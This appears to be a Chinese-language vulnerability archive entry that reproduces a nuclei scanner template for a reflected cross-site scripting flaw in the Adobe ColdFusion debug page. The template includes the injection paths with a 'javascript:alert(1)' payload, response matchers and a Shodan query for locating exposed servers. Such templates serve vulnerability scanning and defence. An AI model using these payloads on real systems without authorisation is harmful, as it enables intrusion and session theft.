---
title: 'coldfusion-debug-xss: Adobe ColdFusion - Cross-Site Scripting'
cve: ''
severity: 高危
type: ''
vendor: adobe
product: Adobe ColdFusion
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/coldfusion-debug-xss.yaml
biupoc_url: https://poc.biu.life/ti/wB42z-P4d0B8ZOOFyrDfKz486amig7uFarcMzNEdwaSi5PoHfbVjMajzPhGpROuY2BaucwR77CyuLdqXfeUJ069rjVH6e-p_m2Lhew0CyIc
references:
- https://www.bennadel.com/blog/4176-mitigating-cross-site-scripting-xss-attacks-with-a-strict-content-security-policy-csp-in-coldfusion-2021.htm
- https://stackoverflow.com/questions/45597947/in-coldfusion-how-to-eliminate-vulnerable-for-cross-site-script
- https://foundeo.com/security/guide/cross-site-scripting/
- https://hackerone.com/reports/1166918
- https://community.adobe.com/questions-582/xss-best-practices-277025
- https://bishopfox.com/blog/adobe-coldfusion-xss-advisory
- https://www.fortiguard.com/encyclopedia/ips/51536
- https://www.experts-exchange.com/articles/10655/Preventing-SQL-Injection-Cross-Site-Scripting-using-ColdFusion.html
- https://coldfusion.adobe.com/2019/08/input-validation-avoid-xss/
- https://www.sentinelone.com/vulnerability-database/cve-2021-21087/
- https://learncfinaweek.com/course/index/section/Security/item/Cross-Site_Scripting_(XSS).html
- https://community.adobe.com/t5/coldfusion/how-to-handle-xss-attack/m-p/8925736
- https://github.com/advisories/ghsa-64gc-rw82-mfm5
- https://pentest-tools.com/vulnerabilities-exploits/adobe-coldfusion-cross-site-scripting_22483
- https://www.exploit-db.com/exploits/36067
- https://nvd.nist.gov/vuln/detail/cve-2023-44352
- https://www.ortussolutions.com/blog/top-coldfusion-security-vulnerabilities-in-2024-and-how-to-prevent-them
- https://www.acunetix.com/vulnerabilities/web/coldfusion-user-agent-cross-site-scripting/
- https://www.invicti.com/web-application-vulnerabilities/adobe-coldfusion-8-multiple-linked-xss-vulnerabilies
- https://community.adobe.com/questions-582/cold-fusion-9-cross-site-scripting-issues-267543
- https://x.com/alone_breecher/status/1681635554998341632
---

# coldfusion-debug-xss: Adobe ColdFusion - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/wB42z-P4d0B8ZOOFyrDfKz486amig7uFarcMzNEdwaSi5PoHfbVjMajzPhGpROuY2BaucwR77CyuLdqXfeUJ069rjVH6e-p_m2Lhew0CyIc) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Adobe ColdFusion
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Adobe ColdFusion debug page contains a cross-site scripting vulnerability when the application is running on a remote host. An attacker can execute arbitrary script in the browser of an unsuspecting user in the context of the affected site. This can allow the attacker to steal cookie-based authentication credentials and launch other attacks.

## PoC

```yaml
id: coldfusion-debug-xss

info:
  name: Adobe ColdFusion - Cross-Site Scripting
  author: dhiyaneshDK
  severity: high
  description: Adobe ColdFusion debug page contains a cross-site scripting vulnerability when the application is running on a remote host. An attacker can execute arbitrary script in the browser of an unsuspecting user in the context of the affected site. This can allow the attacker to steal cookie-based authentication credentials and launch other attacks.
  reference:
    - https://github.com/jaeles-project/jaeles-signatures/blob/master/common/coldfusion-debug-xss.yaml
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:N
    cvss-score: 7.2
    cwe-id: CWE-79,CWE-83
    cpe: cpe:2.3:a:adobe:coldfusion:*:*:*:*:*:*:*:*
  metadata:
    max-request: 2
    shodan-query: http.component:"Adobe ColdFusion"
    product: coldfusion
    vendor: adobe
  tags: adobe,coldfusion,xss,vuln

http:
  - method: GET
    path:
      - '{{BaseURL}}/CFIDE/debug/cf_debugFr.cfm?userPage=javascript:alert(1)'
      - '{{BaseURL}}/cfusion/debug/cf_debugFr.cfm?userPage=javascript:alert(1)'

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '"cf_main_cf" src="javascript:alert(1)"'

      - type: word
        part: header
        words:
          - "text/html"

      - type: status
        status:
          - 200
# digest: 490a00463044022002f358652f269f376110096e06c06793a8c5e34dcdd74e69fbad679f7c1a0d9a02200e6cae2562b7b496a73b1086dc626104232fcc0eb39dec5d91b2226897a34077:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_coldfusion-debug-xss-adobe-coldfusion-cross-site-scripting.yaml`](../../pocs/2025/2025_coldfusion-debug-xss-adobe-coldfusion-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/coldfusion-debug-xss.yaml
- https://www.bennadel.com/blog/4176-mitigating-cross-site-scripting-xss-attacks-with-a-strict-content-security-policy-csp-in-coldfusion-2021.htm
- https://stackoverflow.com/questions/45597947/in-coldfusion-how-to-eliminate-vulnerable-for-cross-site-script
- https://foundeo.com/security/guide/cross-site-scripting/
- https://hackerone.com/reports/1166918
- https://community.adobe.com/questions-582/xss-best-practices-277025
- https://bishopfox.com/blog/adobe-coldfusion-xss-advisory
- https://www.fortiguard.com/encyclopedia/ips/51536
- https://www.experts-exchange.com/articles/10655/Preventing-SQL-Injection-Cross-Site-Scripting-using-ColdFusion.html
- https://coldfusion.adobe.com/2019/08/input-validation-avoid-xss/
- https://www.sentinelone.com/vulnerability-database/cve-2021-21087/
- https://learncfinaweek.com/course/index/section/Security/item/Cross-Site_Scripting_(XSS).html
- https://community.adobe.com/t5/coldfusion/how-to-handle-xss-attack/m-p/8925736
- https://github.com/advisories/ghsa-64gc-rw82-mfm5
- https://pentest-tools.com/vulnerabilities-exploits/adobe-coldfusion-cross-site-scripting_22483
- https://www.exploit-db.com/exploits/36067
- https://nvd.nist.gov/vuln/detail/cve-2023-44352
- https://www.ortussolutions.com/blog/top-coldfusion-security-vulnerabilities-in-2024-and-how-to-prevent-them
- https://www.acunetix.com/vulnerabilities/web/coldfusion-user-agent-cross-site-scripting/
- https://www.invicti.com/web-application-vulnerabilities/adobe-coldfusion-8-multiple-linked-xss-vulnerabilies
- https://community.adobe.com/questions-582/cold-fusion-9-cross-site-scripting-issues-267543
- https://x.com/alone_breecher/status/1681635554998341632
